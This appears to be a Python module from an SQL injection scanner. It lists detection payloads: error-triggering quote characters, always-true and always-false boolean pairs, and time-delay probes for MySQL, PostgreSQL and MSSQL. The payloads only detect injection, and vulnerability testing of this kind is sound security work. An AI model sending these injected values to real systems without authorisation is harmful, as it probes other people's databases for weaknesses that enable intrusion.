"""Test payloads. They only DETECT injection - nothing here reads or changes data."""

# 1) Error-based: break the SQL syntax and look for a database error message.
ERROR_PAYLOADS = ["'", '"', "')", "\\", "1'\"", "';"]

# 2) Boolean-based: (always-true, always-false, description).
#    If the TRUE version looks like the normal page and the FALSE version does not,
#    the input is being evaluated as SQL.
BOOLEAN_PAIRS = [
    ("' AND '1'='1", "' AND '1'='2", "string context"),
    (" AND 1=1", " AND 1=2", "numeric context"),
    ("' AND 1=1-- -", "' AND 1=2-- -", "string context with comment"),
    ('" AND "1"="1', '" AND "1"="2', "double-quote context"),
]

# 3) Time-based: ask the database to sleep for {d} seconds (blind injection).
#    (dbms, payload template)
TIME_PAYLOADS = [
    ("MySQL", "' AND SLEEP({d})-- -"),
    ("MySQL", " AND SLEEP({d})-- -"),
    ("PostgreSQL", "'||(SELECT pg_sleep({d}))||'"),
    ("PostgreSQL", " AND (SELECT 1 FROM pg_sleep({d}))=1"),
    ("MSSQL", "'; WAITFOR DELAY '0:0:{d}'-- -"),
    ("MSSQL", "; WAITFOR DELAY '0:0:{d}'-- -"),
]
